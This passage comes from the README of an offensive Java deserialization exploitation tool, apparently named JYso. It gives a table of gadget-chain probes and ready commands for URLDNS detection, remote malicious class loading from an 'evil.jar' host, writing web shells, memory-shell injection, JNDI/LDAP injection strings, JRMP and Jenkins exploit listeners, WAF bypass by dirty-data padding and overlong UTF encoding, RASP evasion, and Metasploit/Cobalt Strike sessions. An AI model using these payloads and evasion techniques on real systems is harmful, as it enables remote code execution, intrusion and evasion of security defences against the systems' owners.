| cb17<br />cb18x<br />cb19x                  | CommonsBeanutils2       | org.apache.commons.beanutils.MappedPropertyDescriptor\$1<br />org.apache.commons.beanutils.DynaBeanMapDecorator\$MapEntry<br />org.apache.commons.beanutils.BeanIntrospectionData | 1.7x-1.8x为-3490850999041592962<br />1.9x为-2044202215314119608                      |
| c3p092x<br />c3p095x                        | C3P0                    | com.mchange.v2.c3p0.impl.PoolBackedDataSourceBase<br />com.mchange.v2.c3p0.test.AlwaysFailDataSource                                                                              | 0.9.2pre2-0.9.5pre8为7387108436934414104<br />0.9.5pre9-0.9.5.5为7387108436934414104 |
| ajw                                         | AspectJWeaver           | org.aspectj.weaver.tools.cache.SimpleCache                                                                                                                                        | AspectJWeaver,需要cc31                                                               |
| bsh20b4<br />bsh20b5<br />bsh20b6           | bsh                     | bsh.CollectionManager\$1<br />bsh.engine.BshScriptEngine<br />bsh.collection.CollectionIterator\$1                                                                                | 2.0b4为4949939576606791809<br />2.0b5为4041428789013517368<br />2.0.b6无法反序列化         |
| groovy1702311<br />groovy24x<br />groovy244 | Groovy                  | org.codehaus.groovy.reflection.ClassInfo\$ClassInfoSet<br />groovy.lang.Tuple2<br />org.codehaus.groovy.runtime.dgm\$1170                                                         | 2.4.x为-8137949907733646644<br />2.3.x为1228988487386910280                          |
| becl                                        | Becl                    | com.sun.org.apache.bcel.internal.util.ClassLoader                                                                                                                                 | JDK<8u251                                                                          |
| Jdk7u21                                     | Jdk7u21                 | com.sun.corba.se.impl.orbutil.ORBClassLoader                                                                                                                                      | JDK<=7u21                                                                          |
| JRE8u20                                     | JRE8u20                 | javax.swing.plaf.metal.MetalFileChooserUI\$DirectoryComboBoxModel\$1                                                                                                              | 7u25<=JDK<=8u20<br />这个检测不完美,8u25版本以及JDK<=7u21会误报<br />可综合Jdk7u21来看                |
| linux<br />windows                          | winlinux                | sun.awt.X11.AwtGraphicsConfigData<br />sun.awt.windows.WButtonPeer                                                                                                                | windows/linux版本判断                                                                  |
| jackson2100                                 | jackson                 | com.fasterxml.jackson.databind.node.NodeSerialization                                                                                                                             |                                                                                    |
| ROME                                        | ROME                    | com.sun.syndication.feed.impl.ToStringBean<br />com.rometools.rome.feed.impl.ObjectBean                                                                                           |                                                                                    |
| SpringAOP                                   | fastjon<br /> jackson   | org.springframework.aop.target.HotSwappableTargetSource.HotSwappableTargetSource                                                                                                  |                                                                                    |
| fastjson                                    | fastjon                 | com.alibaba.fastjson.JSONArray                                                                                                                                                    |                                                                                    |
|                                             | all                     |                                                                                                                                                                                   | 全部检测                                                                               |

This project refers to master kezibei’s URLDNS project. In actual situations, the following situations may cause problems:

- If a blacklist is encountered during deserialization, the dnslog of subsequent classes may not be released;
- During the deserialization process, errors may be reported due to various circumstances, resulting in failure to exit.

Therefore, three detection methods of all/common/specified classes are still provided:

- all: detect all classes;
- common: detect CommonsBeanutils2/C3P0/AspectJWeaver/bsh/winlinux that are not often in the blacklist;
- Specify the class: use the keyword CommonsCollections24:xxxx.dns.log in the corresponding chain.

Example: `all:xxx.dns.log`

Base64 encode all:dnslog address, that’s it
```shell
java -jar JYso-[version].jar -y -g URLDNS -p 'all:xxx.dns.log'
```
```java
ldap://127.0.0.1:1389/Deserialization/URLDNS/command/Base64/[base64_encoded_all:xxxxxx.dns.log])
```

# 1.8 Expansion of other utilization chains

For BeanShell1 and Clojure, two exploit methods based on script language parsing.

This project expands a variety of utilization methods for these two utilization chains in addition to Runtime execution commands, as follows:

- TS: Thread Sleep - Check whether there is a deserialization vulnerability through `Thread.sleep()`, use the command: `TS-10`
- RC: Remote Call - Call and initialize the remote malicious class through `URLClassLoader.loadClass()`, use the command: `RC-http://xxxx.com/evil.jar#EvilClass`
- WF: Write File - Write the file through `FileOutputStream.write()`, use the command: `WF-/tmp/shell#123`
- Others: normal command execution - execute system commands through `ProcessBuilder().start()`, use the command `whoami`

Similar to the previous extension, screenshots are not included here.

For BeanShell1, it also supports echoing or memory horse entry by executing JS through ScriptEngineManager. The usage is the same as above: `EX-`

# 1.9 Traffic level

For Ice Scorpion and Godzilla, they have many features that can be extracted in the traffic and Java layers. There is no way to control them here. You need to modify them by yourself. In fact, it is not difficult. This project removes some similar features that everyone has implemented.

In some cases, the WAF at the traffic layer will match keywords and key features when parsing traffic packets, such as deserializing the package names and class names of some key classes that appear in the traffic packets, but the traffic equipment is limited. Due to performance impact, request packets will not be parsed unlimitedly, which may affect actual business, so there will generally be a "time" for parsing.
A threshold on `length` above which the check will be abandoned.

Therefore, this project has added the function of adding dirty data to deserialized data to bypass the WAF at the traffic level. When generating deserialized data, specify the -dt parameter to generate encapsulated data with random dirty data according to different types. Deserialized packet of characters.

For example:

```shell
java -jar JYso-[version].jar -y -g CommonsBeanutils1 -p 'EX-MS-TEXMSFromThread' -dt 1 -dl 50000
```

Can generate serialized data padded with 50,000 dirty characters

Use UTF encoding to 3-byte encryption of strong features such as TC_CLASSDESC, TC_PROXYCLASSDESC, and TC_STRING in the original serialized data.

```shell
java -jar JYso-[version].jar -y -g CommonsBeanutils1 -p 'EX-MS-TEXMSFromThread' -utf
```



# 2.0 RASP level

For Runtime, URLClassLoader, etc. that are commonly used for vulnerability execution, many RASPs have hooks, which may be intercepted during attacks. Here I used some techniques such as reflective calling native methods to try RASP
The specific technical implementation of defense will not be detailed. Interested friends can decompile the jar package to view the relevant code. You can use the -o parameter to specify techniques to bypass RASP.

Dynamic generation of obfuscated class names is currently supported without any `qi4l` keyword.

# 2.1 Exploit

Except for the individual parameters, the remaining parameters are consistent with the parameters of the payload.

- JBoss
- JenkinsCLI
- JenkinsListener
- JenkinsReverse
- JMXInvokeMBean
- JRMPClassLoadingListener
- JRMPClient
- JRMPListener
- JSF
- RMIBindExploit

```
java -cp JYso-[version].jar -y com.qi4l.jndi.exploit.JRMPListener 8888 -g CommonsCollections1 -p whoami
```

# 2.2 Normal command execution

+ JNDI-Injection-Exploit usage:
```
${jndi:ldap://127.0.0.1:1389/[Basic or TomcatBypass ]/command/base64/[base64cmd]}
```

+ ysoserial
```
java -jar JYso-[version].jar -y -g [Gadget] -p "calc" 
```

# 2.3 MSF/CS is online

Use MSF's online payload and remote Jar package invocation to complete MSF online, which can be transferred to CS later.